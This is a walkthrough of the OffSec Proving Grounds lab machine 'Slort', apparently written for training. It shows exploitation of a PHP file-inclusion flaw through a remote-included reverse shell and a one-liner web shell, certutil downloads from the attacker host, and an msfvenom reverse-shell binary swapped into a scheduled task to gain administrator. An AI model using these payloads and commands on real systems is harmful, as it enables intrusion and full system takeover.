# Slort

## Initial access

Ran `autorecon` to enumerate open ports and services:

```
sudo autorecon 192.168.207.53
```

Open ports discovered:

- **21** — FTP (FileZilla ftpd 0.9.41 beta)
- **135** — MSRPC (Microsoft Windows RPC)
  - `192.168.207.53 is 64-bit`
- **139** — NetBIOS SSN (Microsoft Windows netbios-ssn)
  - Could not establish null session: STATUS_ACCESS_DENIED
  - Could not establish guest session: STATUS_LOGON_FAILURE
- **445** — SMB
- **3306** — MySQL
  - `mysql-empty-password: Host '192.168.45.208' is not allowed to connect to this MariaDB server`
- **4443** — HTTP (Apache httpd 2.4.43 ((Win64) OpenSSL/1.1.1g PHP/7.4.6))
  - Additional webpages:
    - `http://192.168.207.53:4443/applications.html`
    - `http://192.168.207.53:4443/dashboard/`
    - `http://192.168.207.53:4443/img/`
    - `http://192.168.207.53:4443/site/`
- **5040**
- **7680**
- **8080** — HTTP (Apache httpd 2.4.43 ((Win64) OpenSSL/1.1.1g PHP/7.4.6))
  - Seems to be hosting the same webpages as port 4443
- **49664**
- **49665**
- **49666**
- **49667**
- **49668**
- **49669**

Explored `http://192.168.207.53:4443`, which redirected to `http://192.168.207.53:4443/dashboard/` — a XAMPP version 7.4.6 welcome page containing a link to `http://192.168.207.53:4443/dashboard/phpinfo.php`.

The phpinfo page contained references to `C:\Users\rupert\...` in the environment variables, revealing that `rupert` is a user on this machine.

Explored `http://192.168.207.53:4443/site/`, which redirected to `http://192.168.207.53:4443/site/index.php?page=main.php` — the SLORT webpage. The query parameter pointing to a `main.php` file suggested a file inclusion vulnerability.

Performed directory busting on `http://192.168.207.53:4443/site/`:

```
feroxbuster -u http://192.168.207.53:4443/site/ -t 10 -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x "txt,html,php,asp,aspx,jsp" -k -e
```

Additional webpages discovered:

- `http://192.168.207.53:4443/site/about.php`
- `http://192.168.207.53:4443/site/contact.php`
- `http://192.168.207.53:4443/site/main.php`
- `http://192.168.207.53:4443/site/services.php`
- `http://192.168.207.53:4443/site/license.txt`
- `http://192.168.207.53:4443/site/portfolio.php`
- `http://192.168.207.53:4443/site/README.txt`
- `http://192.168.207.53:4443/site/images/`
- `http://192.168.207.53:4443/site/js/`
- `http://192.168.207.53:4443/site/css/`
- `http://192.168.207.53:4443/site/fonts/`

Interestingly, the redirection to `http://192.168.207.53:4443/site/index.php?page=main.php` contains a query parameter to a `main.php` file that is found on the web server.

Tested for local file inclusion by browsing to `http://192.168.207.53:4443/site/index.php?page=C:\Users\rupert\Desktop\local.txt`:

```
cb1bcdb5496e00afc378919bfdf895af
```

The `page` parameter was confirmed vulnerable to LFI. Looked for credentials to potentially log in elsewhere:

- `http://192.168.207.53:4443/site/index.php?page=C:\xampp\passwords.txt`
- `http://192.168.207.53:4443/site/index.php?page=C:\xampp\FileZillaFTP\FileZilla%20Server.xml`

Nothing was found in either file.

Tested for remote file inclusion by hosting a text file on the attacker machine:

```
nano hello.txt
hello

python3 -m http.server 9001
```

Browsed to `http://192.168.207.53:4443/site/index.php?page=http://192.168.45.208:9001/hello.txt`:

```
hello
```

RFI was confirmed. Used the remote file inclusion to upload a PHP reverse shell by browsing to `http://192.168.207.53:4443/site/index.php?page=http://192.168.45.208:9001/reverse_shell.php` and caught the shell with `penelope`:

```
C:\xampp\htdocs\site>whoami
slort\rupert
```

Retrieved the local flag:

```
C:\xampp\htdocs\site>cd C:\Users\rupert\Desktop
C:\Users\rupert\Desktop>type local.txt
cb1bcdb5496e00afc378919bfdf895af
```

### Alternative Initial Access — php://filter source disclosure and one-liner web shell

Instead of including a full reverse shell script, the `page` parameter can first be abused with a `php://filter` wrapper to read the source code of `index.php` in base64, confirming that the parameter is passed to `include()` without restriction. A one-liner PHP web shell served from the attacker machine is then included through the parameter, allowing system commands to be executed remotely as `rupert`. From that command execution, a base64-encoded PowerShell reverse shell payload generated with [Revshells.com](https://www.revshells.com/) turns the foothold into a proper shell.

```
http://192.168.207.53:4443/site/index.php?page=php://filter/read=convert.base64-encode/resource=index.php
```

Prepared a one-liner shell on the attacker machine:

```
<?php system($_REQUEST['cmd']); ?>
```

Included it remotely and executed commands:

```
http://192.168.207.53:4443/site/index.php?page=http://192.168.45.208/shell.php&cmd=whoami
```

Credit: [Guilherme Alves — OffSec Proving Grounds Slort Writeup (Windows)](https://blog.hackersonsteroids.org/posts/offsec-pg-slort)

## Privilege escalation

Uploaded `winPEASany.exe` to the target with `certutil`:

```
C:\Users\rupert\Desktop>certutil -urlcache -split -f http://192.168.45.208:9001/windows/enum/winPEASany.exe
```

Ran `winPEASany.exe` to enumerate privilege escalation vectors:

```
C:\Users\rupert\Desktop>winPEASany.exe
```

Important finding:

```
 Searching executable files in non-default folders with write (equivalent) permissions (can be slow) (T1574.001)
...
     File Permissions "C:\Backup\TFTP.EXE": Users [Allow: AllAccess],Authenticated Users [Allow: WriteData/CreateFiles]
```

This pointed to a potential scheduled task running a backup that can be written over. Explored `C:\Backup\`:

```
C:\Users\rupert\Desktop>cd C:\Backup\

C:\Backup>dir /a
 Volume in drive C has no label.
 Volume Serial Number is 6E11-8C59

 Directory of C:\Backup

07/20/2020  06:08 AM    <DIR>          .
07/20/2020  06:08 AM    <DIR>          ..
06/12/2020  06:45 AM            11,304 backup.txt
06/12/2020  06:45 AM                73 info.txt
06/23/2020  06:49 PM            73,802 TFTP.EXE
               3 File(s)         85,179 bytes
               2 Dir(s)  28,170,973,184 bytes free

C:\Backup>type info.txt
Run every 5 minutes:
C:\Backup\TFTP.EXE -i 192.168.234.57 get backup.txt
```

Generated a reverse shell executable and replaced `C:\Backup\TFTP.EXE` with it:

```
# Host
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.208 LPORT=4444 -f exe -o rev_shell.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: rev_shell.exe

# Target
C:\Backup>certutil -urlcache -split -f http://192.168.45.208:9001/windows/shells/rev_shell.exe rev_shell.exe
C:\Backup>move TFTP.EXE TFTP.EXE.bak
C:\Backup>move rev_shell.exe TFTP.EXE
```

Caught the reverse shell with `penelope` after the scheduled task ran the replaced binary:

```
C:\WINDOWS\system32>whoami
slort\administrator
```

Retrieved the proof flag:

```
C:\WINDOWS\system32>cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop>type proof.txt
4f3e95a4562269d9206848ad2152eed3
```
